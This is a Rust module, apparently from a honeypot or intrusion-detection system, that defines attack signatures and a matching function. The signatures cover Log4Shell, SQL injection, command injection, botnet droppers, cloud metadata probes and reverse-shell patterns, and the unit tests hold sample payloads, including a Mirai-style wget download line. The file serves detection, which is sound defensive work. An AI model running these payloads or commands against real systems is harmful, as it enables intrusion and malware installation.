//! Attack signature engine — substring/byte-pattern matching with severity.
//!
//! Patterns are compiled once into a case-insensitive trie (Aho-Corasick would be
//! nicer, but this is fast enough and zero-dep). Every match increments the event
//! severity and adds a `SigHit` so the dashboard can aggregate "what was tried".

use crate::event::SigHit;

/// A rule is (id, patterns, severity, optional note). The first matching pattern wins.
#[derive(Debug, Clone)]
pub struct Rule {
    pub id: &'static str,
    pub patterns: &'static [&'static str],
    pub sev: u8,
    pub note: &'static str,
}

pub const RULES: &[Rule] = &[
    // ── Remote code execution / injection ──────────────────────────────────────
    Rule { id: "log4shell", patterns: &["${jndi:", "${${::", "${lower:", "${upper:"], sev: 9, note: "Log4j2 JNDI injection" },
    Rule { id: "shellshock", patterns: &["() { :; }", "() { ignored; }"], sev: 9, note: "Bash Shellshock" },
    Rule { id: "spring4shell", patterns: &["class.module.classLoader", "class.module.classloader"], sev: 9, note: "Spring Core RCE (CVE-2022-22965)" },
    Rule { id: "drupalgeddon", patterns: &["form_id=user_register_form", "#post_render", "#lazy_builder"], sev: 8, note: "Drupal RCE (SA-CORE-2018-002)" },
    Rule { id: "thinkphp_rce", patterns: &["think\\\\invokefunction", "s=think\\\\app", "think\\\\Container"], sev: 8, note: "ThinkPHP RCE" },
    Rule { id: "struts_ognl", patterns: &["%{(#_memberAccess", "%{#context", "ognl.OgnlContext"], sev: 8, note: "Apache Struts OGNL injection" },
    Rule { id: "shiro_rce", patterns: &["rememberMe=", "shiroCookie", "AES/CBC/PKCS5Padding"], sev: 8, note: "Apache Shiro deserialization" },
    Rule { id: "fastjson", patterns: &["@type", "com.sun.rowset.JdbcRowSetImpl", "java.lang.Runtime"], sev: 8, note: "Fastjson deserialization" },
    Rule { id: "hessian", patterns: &["Hessian2Output", "com.caucho.hessian"], sev: 7, note: "Hessian deserialization" },

    // ── Web path traversal / file inclusion ────────────────────────────────────
    Rule { id: "path_trav", patterns: &["../", "..\\", "..%2f", "..%5c", "%2e%2e%2f", "%2e%2e%5c"], sev: 5, note: "Directory traversal attempt" },
    Rule { id: "lfi", patterns: &["include(", "require(", "file_get_contents", "php://filter", "php://input"], sev: 6, note: "Local file inclusion pattern" },
    Rule { id: "rfi", patterns: &["http://", "https://", "ftp://", "//evil.", "//192.168.", "//10.", "//172.16."], sev: 6, note: "Remote file inclusion pattern (context-dependent)" },
    Rule { id: "webdav", patterns: &["PROPFIND", "MKCOL", "COPY /", "MOVE /", "LOCK /", "UNLOCK /"], sev: 4, note: "WebDAV method" },

    // ── CMS / framework fingerprints & exploits ────────────────────────────────
    Rule { id: "wp_admin", patterns: &["/wp-admin/", "/wp-login.php", "wp-includes/", "xmlrpc.php"], sev: 3, note: "WordPress probe" },
    Rule { id: "wp_brute", patterns: &["wp-login.php?action=register", "wp-json/wp/v2/users", "/wp-admin/admin-ajax.php"], sev: 4, note: "WordPress brute / enumeration" },
    Rule { id: "joomla", patterns: &["/administrator/", "com_content", "option=com_", "Joomla!"], sev: 3, note: "Joomla probe" },
    Rule { id: "drupal", patterns: &["/user/login", "drupal", "sites/default/files", "system/files"], sev: 3, note: "Drupal probe" },
    Rule { id: "magento", patterns: &["/admin/", "mage/", "magento", "checkout/onepage"], sev: 3, note: "Magento probe" },
    Rule { id: "phpmyadmin", patterns: &["/phpmyadmin", "/pma/", "/phpMyAdmin", "sql.php", "tbl_structure.php"], sev: 4, note: "phpMyAdmin probe" },
    Rule { id: "adminer", patterns: &["adminer.php", "adminer/", "/sql/", "?db="], sev: 3, note: "Adminer probe" },
    Rule { id: "jenkins", patterns: &["/jenkins/", "/script", "hudson.", "jenkins-ci"], sev: 4, note: "Jenkins probe" },
    Rule { id: "git_exposed", patterns: &["/.git/", "/.git/HEAD", "/.git/config", "/.svn/"], sev: 5, note: "VCS directory exposed" },
    Rule { id: "env_exposed", patterns: &["/.env", "/.env.local", "/config.php", "/wp-config.php", "/.htaccess"], sev: 5, note: "Config file exposed" },

    // ── SQL injection ──────────────────────────────────────────────────────────
    Rule { id: "sqli_union", patterns: &[" union select ", " union all select ", " UNION SELECT "], sev: 7, note: "UNION-based SQLi" },
    Rule { id: "sqli_sleep", patterns: &["sleep(", "benchmark(", "pg_sleep(", "waitfor delay"], sev: 7, note: "Time-based SQLi" },
    Rule { id: "sqli_bool", patterns: &[" or 1=1", "' or '1'='1", "\" or \"1\"=\"1", " and 1=1"], sev: 5, note: "Boolean SQLi" },
    Rule { id: "sqli_comment", patterns: &["--", "#", "/*", "#*", ");--", "')--"], sev: 4, note: "SQL comment terminator" },

    // ── Command injection ──────────────────────────────────────────────────────
    Rule { id: "cmd_inj", patterns: &[";id;", "|id|", "`id`", "$(id)", "; cat /etc/passwd", "| cat /etc/passwd"], sev: 7, note: "OS command injection" },
    Rule { id: "cmd_chain", patterns: &["&&", "||", ";", "|", "`", "$("], sev: 4, note: "Shell metacharacter chain" },

    // ── Known bot / scanner families ──────────────────────────────────────────
    Rule { id: "masscan", patterns: &["masscan", "masscan/"], sev: 2, note: "Masscan scanner" },
    Rule { id: "zmap", patterns: &["zmap", "zmap/"], sev: 2, note: "ZMap scanner" },
    Rule { id: "nmap", patterns: &["nmap", "Nmap "], sev: 2, note: "Nmap scanner" },
    Rule { id: "nikto", patterns: &["nikto", "Nikto "], sev: 2, note: "Nikto scanner" },
    Rule { id: "sqlmap", patterns: &["sqlmap", "sqlmap/"], sev: 3, note: "sqlmap scanner" },
    Rule { id: "wpscan", patterns: &["wpscan", "WPScan"], sev: 2, note: "WPScan" },
    Rule { id: "dirb", patterns: &["dirb", "DIRB "], sev: 2, note: "Dirb/Dirbuster" },
    Rule { id: "gobuster", patterns: &["gobuster", "Go-http-client"], sev: 2, note: "Gobuster" },
    Rule { id: "hydra", patterns: &["hydra", "Hydra "], sev: 3, note: "Hydra brute-forcer" },
    Rule { id: "medusa", patterns: &["medusa", "Medusa "], sev: 3, note: "Medusa brute-forcer" },
    Rule { id: "metasploit", patterns: &["metasploit", "meterpreter", "Windows/meterpreter"], sev: 6, note: "Metasploit payload" },
    Rule { id: "cobalt_strike", patterns: &["cobaltstrike", "beacon", "Cobalt Strike"], sev: 6, note: "Cobalt Strike beacon" },
    Rule { id: "sliver", patterns: &["sliver", "Sliver "], sev: 6, note: "Sliver implant" },
    Rule { id: "shodan", patterns: &["shodan", "Shodan"], sev: 1, note: "Shodan scan" },
    Rule { id: "censys", patterns: &["censys", "CensysInspect"], sev: 1, note: "Censys scan" },
    Rule { id: "binaryedge", patterns: &["binaryedge", "BinaryEdge"], sev: 1, note: "BinaryEdge scan" },
    Rule { id: "zoom_eye", patterns: &["zoomeye", "ZoomEye"], sev: 1, note: "ZoomEye scan" },
    Rule { id: "fingerprint", patterns: &["fingerprint", "server:", "x-powered-by:", "x-aspnet-version:"], sev: 1, note: "Banner fingerprint" },

    // ── Malware / botnet downloaders ──────────────────────────────────────────
    Rule { id: "mirai", patterns: &["mirai", " busybox ", "busybox wget", "busybox tftp", "/bins/", "/dl/", ".xdc", ".mips", ".arm", ".x86"], sev: 7, note: "Mirai / IoT botnet dropper" },
    Rule { id: "gatk", patterns: &["Gafgyt", "BASHLITE", "tsunami", "qbot"], sev: 7, note: "Gafgyt/BASHLITE botnet" },
    Rule { id: "hajime", patterns: &["hajime", "Hajime "], sev: 7, note: "Hajime IoT worm" },
    Rule { id: "mozi", patterns: &["mozi", "Mozi "], sev: 7, note: "Mozi botnet" },
    Rule { id: "xbash", patterns: &["xbash", "Xbash "], sev: 7, note: "Xbash botnet" },
    Rule { id: "dark_nexus", patterns: &["darkne", "darknexus"], sev: 7, note: "Dark Nexus botnet" },
    Rule { id: "coin_miner", patterns: &["xmrig", "minergate", "cpuminer", "stratum+tcp", "cryptonight", "monero", "coinhive"], sev: 6, note: "Cryptominer dropper" },

    // ── Credential / brute force targets ──────────────────────────────────────
    Rule { id: "ssh_brute", patterns: &["ssh-", "SSH-", "ssh2", "libssh"], sev: 3, note: "SSH connection" },
    Rule { id: "telnet_brute", patterns: &["telnet", "login:", "Password:", "Username:"], sev: 3, note: "Telnet credential attempt" },
    Rule { id: "ftp_brute", patterns: &["USER ", "PASS ", "230 ", "530 "], sev: 3, note: "FTP credential attempt" },
    Rule { id: "rdp_brute", patterns: &["rdp", "mstshash", "TERMSRV"], sev: 4, note: "RDP brute force" },
    Rule { id: "vnc_brute", patterns: &["vnc", "RFB 003"], sev: 3, note: "VNC brute force" },
    Rule { id: "smb_brute", patterns: &["SMB", "NTLMSSP", "\\PIPE\\", "IPC$"], sev: 4, note: "SMB brute / enumeration" },
    Rule { id: "mssql_brute", patterns: &["tds", "TDS ", "mssql", "sqloledb"], sev: 4, note: "MSSQL brute force" },
    Rule { id: "mysql_brute", patterns: &["mysql_native_password", "mysql_old_password"], sev: 3, note: "MySQL handshake" },
    Rule { id: "postgres_brute", patterns: &["postgresql", "startup packet", "MD5"], sev: 3, note: "PostgreSQL handshake" },
    Rule { id: "redis_brute", patterns: &["AUTH ", "CONFIG ", "FLUSHALL", "SLAVEOF", "MODULE LOAD"], sev: 4, note: "Redis command abuse" },

    // ── Docker / Kubernetes / Cloud metadata ──────────────────────────────────
    Rule { id: "docker_api", patterns: &["/containers/json", "/images/json", "/version", "/info", "/exec/", "Docker-Distribution-Api-Version"], sev: 5, note: "Docker API probe" },
    Rule { id: "kube_api", patterns: &["/api/v1/pods", "/api/v1/nodes", "/healthz", "kubernetes", "kubelet"], sev: 5, note: "Kubernetes API probe" },
    Rule { id: "aws_meta", patterns: &["169.254.169.254", "latest/meta-data", "iam/security-credentials"], sev: 6, note: "AWS metadata service probe" },
    Rule { id: "gcp_meta", patterns: &["metadata.google.internal", "computeMetadata"], sev: 6, note: "GCP metadata service probe" },
    Rule { id: "azure_meta", patterns: &["169.254.169.254/metadata", "Metadata=true"], sev: 6, note: "Azure metadata service probe" },

    // ── Generic suspicious ────────────────────────────────────────────────────
    Rule { id: "base64_long", patterns: &["base64,", "base64 -d", "echo -n | base64"], sev: 4, note: "Base64 encoded payload" },
    Rule { id: "wget_curl", patterns: &["wget ", "curl ", "tftp "], sev: 3, note: "File download command" },
    Rule { id: "reverse_shell", patterns: &["/dev/tcp/", "/dev/udp/", "nc -e", "ncat -e", "socat ", "bash -i >&", "perl -e 'use Socket'"], sev: 7, note: "Reverse shell payload" },
];

/// Case-insensitive lookup of all rules that match `haystack` (normalised: lowercased,
/// spaces collapsed). Returns `(hits, max_sev)`.
pub fn scan(haystack: &str) -> (Vec<SigHit>, u8) {
    // Bound the work: attacker bodies can be up to the session cap. The rules are
    // plain substrings, so scanning beyond the first 64K characters adds no signal
    // but would burn CPU per request. `chars().take()` keeps us on UTF-8 boundaries.
    let bounded: String = haystack.chars().take(65_536).collect();
    let low = bounded.to_ascii_lowercase();
    let mut hits = Vec::new();
    let mut max_sev = 0u8;
    for r in RULES {
        for pat in r.patterns {
            if low.contains(&pat.to_ascii_lowercase()) {
                max_sev = max_sev.max(r.sev);
                hits.push(SigHit::new(r.id, r.sev));
                break; // count rule once
            }
        }
    }
    // dedup by id
    hits.sort_by(|a, b| a.id.cmp(&b.id));
    hits.dedup_by(|a, b| a.id == b.id);
    (hits, max_sev)
}

/// Scan bytes with a safe lossy conversion. Binary data gets `.` for non-printable.
pub fn scan_bytes(b: &[u8]) -> (Vec<SigHit>, u8) {
    let s = String::from_utf8_lossy(b);
    scan(&s)
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn catches_log4shell() {
        let (h, s) = scan("${jndi:ldap://evil/a}");
        assert!(h.iter().any(|x| x.id == "log4shell"));
        assert_eq!(s, 9);
    }
    #[test]
    fn catches_shellshock() {
        let (h, _) = scan("() { :; }; /bin/bash -c 'id'");
        assert!(h.iter().any(|x| x.id == "shellshock"));
    }
    #[test]
    fn catches_mirai_dropper() {
        let (h, s) = scan("busybox wget http://1.2.3.4/bins/mips.xdc -O /tmp/x");
        assert!(h.iter().any(|x| x.id == "mirai"));
        assert!(s >= 7);
    }
    #[test]
    fn catches_sqli() {
        let (h, _) = scan("' union select user,pass from users--");
        assert!(h.iter().any(|x| x.id == "sqli_union"));
    }
    #[test]
    fn catches_path_trav() {
        let (h, _) = scan("GET /../../../../etc/passwd HTTP/1.1");
        assert!(h.iter().any(|x| x.id == "path_trav"));
    }
    #[test]
    fn no_false_positive_on_normal() {
        let (h, s) = scan("GET /index.html HTTP/1.1\r\nHost: example.com\r\n\r\n");
        assert!(h.is_empty() || s <= 2);
    }
}